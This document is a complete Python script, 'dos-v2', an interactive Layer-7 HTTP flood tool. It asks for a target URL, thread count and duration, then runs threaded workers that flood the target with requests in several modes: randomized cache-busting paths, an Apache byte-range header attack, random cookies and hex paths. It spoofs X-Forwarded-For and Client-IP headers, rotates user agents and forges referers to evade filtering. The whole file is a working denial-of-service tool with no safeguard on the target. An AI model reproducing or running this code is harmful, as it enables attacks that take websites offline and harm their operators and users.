#!/usr/bin/env python3
"""dos-v2 — L7 GET load generator, interactive terminal edition.

Python 3.12 | pip install yarl
"""
from __future__ import annotations

import os
import random
import signal
import socket
import ssl
import sys
import threading
import time
from typing import Callable, Optional, TypeVar
from urllib.parse import quote

from yarl import URL


# ==========================================================================
# Counters
# ==========================================================================
class Counter:
    __slots__ = ("_v", "_lock")
    def __init__(self, v: int = 0) -> None:
        self._v = v
        self._lock = threading.Lock()
    def add(self, n: int = 1) -> None:
        with self._lock:
            self._v += n
    def reset(self) -> None:
        with self._lock:
            self._v = 0
    def __int__(self) -> int:
        with self._lock:
            return self._v


REQ_SENT   = Counter()
BYTES_SENT = Counter()
CONN_OK    = Counter()
REQ_OK     = Counter()
REQ_ERR    = Counter()


def reset_counters() -> None:
    for c in (REQ_SENT, BYTES_SENT, CONN_OK, REQ_OK, REQ_ERR):
        c.reset()


# ==========================================================================
# Pools + TLS
# ==========================================================================
UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
]

REFERERS = [
    "https://www.google.com/search?q=",
    "https://www.facebook.com/l.php?u=",
    "https://www.youtube.com/redirect?q=",
    "https://twitter.com/intent/tweet?url=",
]

KINDS = ("GET", "GET_RAND", "APACHE", "COOKIE", "PPS", "RHEX")

_SSL = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE
_SSL.minimum_version = ssl.TLSVersion.TLSv1_2


def spoof_ip() -> str:
    return f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"


def rand_path(base: str) -> str:
    r = random.randint(100000, 999999)
    ext = random.choice(["", ".js", ".css", ".png", ".jpg", ".svg", ".ico", ".woff2"])
    if random.random() < 0.5:
        return f"{base.rstrip('/')}/{r}{ext}?v={random.randint(1,99999)}"
    return f"{base.rstrip('/')}/{r}/{random.randint(10,99)}{ext}"


# ==========================================================================
# Payload builder — unchanged
# ==========================================================================
class PayloadBuilder:
    def __init__(self, url: URL, method: str):
        self.url = url
        self.method = method
        self.host = url.raw_authority
        port = url.port or (443 if url.scheme.lower() == "https" else 80)
        self.target = (url.host, port)
        self.is_tls = url.scheme.lower() == "https"
        self.base_path = url.raw_path_qs.split("?")[0] or "/"
        self.path_qs = url.raw_path_qs or "/"

    def _random_headers(self) -> str:
        sp = spoof_ip()
        return (
            f"User-Agent: {random.choice(UAS)}\r\n"
            f"Referer: {random.choice(REFERERS)}{quote(self.url.human_repr())}\r\n"
            f"X-Forwarded-For: {sp}\r\n"
            f"Client-IP: {sp}\r\n"
        )

    def _base(self, path: Optional[str] = None) -> str:
        return (
            f"{self.method} {path or self.path_qs} HTTP/1.1\r\n"
            f"Host: {self.host}\r\n"
            f"Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8\r\n"
            f"Accept-Language: en-US,en;q=0.9\r\n"
            f"Accept-Encoding: gzip, deflate, br\r\n"
            f"Cache-Control: max-age=0\r\n"
            f"Connection: keep-alive\r\n"
            f"Sec-Fetch-Dest: document\r\n"
            f"Sec-Fetch-Mode: navigate\r\n"
            f"Sec-Fetch-Site: none\r\n"
            f"Sec-Fetch-User: ?1\r\n"
            f"Pragma: no-cache\r\n"
            f"Upgrade-Insecure-Requests: 1\r\n"
            + self._random_headers()
        )

    def get(self) -> bytes:
        return (self._base() + "\r\n").encode()

    def get_random(self) -> bytes:
        return (self._base(rand_path(self.base_path)) + "\r\n").encode()

    def apache(self) -> bytes:
        rng = ",".join("5-%d" % i for i in range(1, 1024))
        return (self._base() + f"Range: bytes=0-,{rng}\r\n\r\n").encode()

    def cookies(self) -> bytes:
        ck = (
            f"Cookie: _ga=GA{random.randint(1000,99999)}; "
            f"_gat=1; __cfduid={os.urandom(16).hex()}; "
            f"{os.urandom(3).hex()}={os.urandom(16).hex()}\r\n"
        )
        return (self._base() + ck + "\r\n").encode()

    def pps(self) -> bytes:
        return (
            f"{self.method} {self.path_qs} HTTP/1.0\r\n"
            f"Host: {self.host}\r\n\r\n"
        ).encode()

    def rhex(self) -> bytes:
        h = os.urandom(random.choice([32, 64, 128])).hex()
        return (self._base(f"/{h}") + "\r\n").encode()


# ==========================================================================
# Worker
# ==========================================================================
class FloodWorker(threading.Thread):
    def __init__(self, builder: PayloadBuilder, rpc: int, event: threading.Event, kind: str):
        super().__init__(daemon=True)
        self.builder = builder
        self.rpc = max(1, rpc)
        self.event = event
        self.kind = kind

    def _open(self) -> Optional[socket.socket]:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            sock.settimeout(3.0)
            sock.connect(self.builder.target)
            if self.builder.is_tls:
                sock = _SSL.wrap_socket(sock, server_hostname=self.builder.url.host)
            sock.settimeout(0.9)
            CONN_OK.add()
            return sock
        except OSError:
            REQ_ERR.add()
            return None

    def _send(self, sock: socket.socket, payload: bytes) -> bool:
        try:
            sock.sendall(payload)
            BYTES_SENT.add(len(payload))
            REQ_SENT.add()
            REQ_OK.add()
            return True
        except OSError:
            REQ_ERR.add()
            return False

    def run(self) -> None:
        self.event.wait()
        gen = {
            "GET": self.builder.get,
            "GET_RAND": self.builder.get_random,
            "APACHE": self.builder.apache,
            "COOKIE": self.builder.cookies,
            "PPS": self.builder.pps,
            "RHEX": self.builder.rhex,
        }.get(self.kind, self.builder.get)

        while self.event.is_set():
            sock = self._open()
            if sock is None:
                time.sleep(0.05)
                continue
            try:
                for _ in range(self.rpc):
                    if not self.event.is_set():
                        break
                    if not self._send(sock, gen()):
                        break
            finally:
                try:
                    sock.close()
                except OSError:
                    pass


# ==========================================================================
# Attack controller
# ==========================================================================
class Attack:
    def __init__(self, url: URL, threads: int, rpc: int, kind: str, duration: int):
        self.url = url
        self.threads = threads
        self.rpc = rpc
        self.kind = kind
        self.duration = duration
        self.event = threading.Event()
        self.workers: list[FloodWorker] = []
        self.started = 0.0
        self._dur_timer: Optional[threading.Timer] = None
        self._stopped = threading.Event()

    def start(self) -> None:
        self.started = time.time()
        builder = PayloadBuilder(self.url, "GET")
        for _ in range(self.threads):
            w = FloodWorker(builder, self.rpc, self.event, self.kind)
            w.start()
            self.workers.append(w)
        self.event.set()
        if self.duration > 0:
            self._dur_timer = threading.Timer(self.duration, self.stop)
            self._dur_timer.daemon = True
            self._dur_timer.start()

    def stop(self) -> None:
        if self._stopped.is_set():
            return
        self._stopped.set()
        if self._dur_timer is not None:
            self._dur_timer.cancel()
        self.event.clear()
        for w in self.workers:
            w.join(timeout=2.0)

    def elapsed(self) -> float:
        return time.time() - self.started if self.started else 0.0


# ==========================================================================
# Interactive prompts — replaces the Tk form
# ==========================================================================
T = TypeVar("T")


def ask(prompt: str, default: T, cast: Callable[[str], T], hint: str = "") -> T:
    """Prompt once; on parse error, print the hint and re-ask (mirrors messagebox loop)."""
    while True:
        suffix = f" [{default}]" if default != "" else ""
        raw = input(f"{prompt}{suffix}: ").strip()
        if raw == "":
            return default
        try:
            return cast(raw)
        except (ValueError, TypeError):
            print(f"  ! {hint or 'invalid input'}", file=sys.stderr)


def ask_choice(prompt: str, options: list[str], default: str) -> str:
    joined = " / ".join(options)
    while True:
        raw = input(f"{prompt} ({joined}) [{default}]: ").strip()
        if raw == "":
            return default
        up = raw.upper()
        if up in options:
            return up
        print(f"  ! must be one of: {joined}", file=sys.stderr)


def ask_url(prompt: str, default: str) -> URL:
    while True:
        raw = input(f"{prompt} [{default}]: ").strip() or default
        if not raw.startswith(("http://", "https://")):
            print("  ! URL must start with http:// or https://", file=sys.stderr)
            continue
        try:
            return URL(raw)
        except ValueError as e:
            print(f"  ! invalid URL: {e}", file=sys.stderr)


def confirm(prompt: str, default_yes: bool = True) -> bool:
    d = "Y/n" if default_yes else "y/N"
    raw = input(f"{prompt} [{d}]: ").strip().lower()
    if raw == "":
        return default_yes
    return raw in ("y", "yes")


def collect_config() -> tuple[URL, int, int, str, int]:
    print("── dos-v2 ──")
    url    = ask_url("Target URL", "https://example.com")
    threads = ask("Threads (1-1000)", 100, int, "threads must be an integer in [1,1000]")
    if not 1 <= threads <= 1000:
        print("  ! out of range, using 100", file=sys.stderr)
        threads = 100
    rpc    = ask("RPC (1-200)", 10, int, "rpc must be an integer in [1,200]")
    if not 1 <= rpc <= 200:
        print("  ! out of range, using 10", file=sys.stderr)
        rpc = 10
    kind   = ask_choice("Method", list(KINDS), "GET")
    dur    = ask("Duration seconds (0 = until Ctrl+C)", 60, int, "duration must be an integer >= 0")
    if dur < 0:
        print("  ! negative, using 60", file=sys.stderr)
        dur = 60
    return url, threads, rpc, kind, dur


# ==========================================================================
# Live stats + log
# ==========================================================================
class Printer:
    def __init__(self, log_path: Optional[str] = None):
        self.log_fh = open(log_path, "a", encoding="utf-8") if log_path else None
        self._prev_bytes = 0
        self._prev_req = 0
        self._prev_t = time.time()
        self._last_render = 0.0
        self._tty = sys.stderr.isatty()

    def reset_window(self) -> None:
        self._prev_bytes = 0
        self._prev_req = 0
        self._prev_t = time.time()

    def line(self, s: str) -> None:
        if self.log_fh is not None:
            self.log_fh.write(s + "\n")
            self.log_fh.flush()
        print(s, file=sys.stderr)

    def render(self, attack: Attack) -> None:
        now = time.time()
        if now - self._last_render < 0.25:
            return
        self._last_render = now
        dt = max(now - self._prev_t, 1e-3)
        b, r = int(BYTES_SENT), int(REQ_SENT)
        bps = (b - self._prev_bytes) / dt
        rps = (r - self._prev_req) / dt
        self._prev_bytes, self._prev_req, self._prev_t = b, r, now
        if not self._tty:
            return
        sys.stderr.write(
            f"\rCONN:{int(CONN_OK):>7}  OK:{int(REQ_OK):>8}  ERR:{int(REQ_ERR):>7}  "
            f"REQ:{r:>8} ({rps:>6.0f}/s)  {bps/1024:>8.1f} KiB/s  {int(attack.elapsed()):>5}s"
        )
        sys.stderr.flush()

    def finish_line(self) -> None:
        if self._tty:
            sys.stderr.write("\n")
            sys.stderr.flush()

    def close(self) -> None:
        if self.log_fh is not None:
            self.log_fh.close()
            self.log_fh = None


# ==========================================================================
# Main
# ==========================================================================
def main() -> int:
    try:
        url, threads, rpc, kind, duration = collect_config()
    except (KeyboardInterrupt, EOFError):
        print("\naborted", file=sys.stderr)
        return 130

    printer = Printer()
    reset_counters()
    printer.reset_window()

    attack = Attack(url, threads, rpc, kind, duration)

    stop_evt = threading.Event()
    def _on_signal(signum, frame):
        stop_evt.set()
        printer.line(f"[!] signal {signum}, stopping")
        attack.stop()

    signal.signal(signal.SIGINT,  _on_signal)
    signal.signal(signal.SIGTERM, _on_signal)

    printer.line(
        f"[+] started {url.human_repr()} threads={threads} rpc={rpc} "
        f"kind={kind} duration={duration or 'inf'}"
    )
    attack.start()

    try:
        while not stop_evt.is_set():
            if duration > 0 and attack.elapsed() >= duration:
                break
            printer.render(attack)
            time.sleep(0.1)
    finally:
        attack.stop()
        printer.finish_line()
        printer.line(
            f"[+] stopped  REQ={int(REQ_SENT)} OK={int(REQ_OK)} "
            f"ERR={int(REQ_ERR)} CONN={int(CONN_OK)} bytes={int(BYTES_SENT)} "
            f"elapsed={attack.elapsed():.1f}s"
        )
        printer.close()

    return 0


if __name__ == "__main__":
    raise SystemExit(main())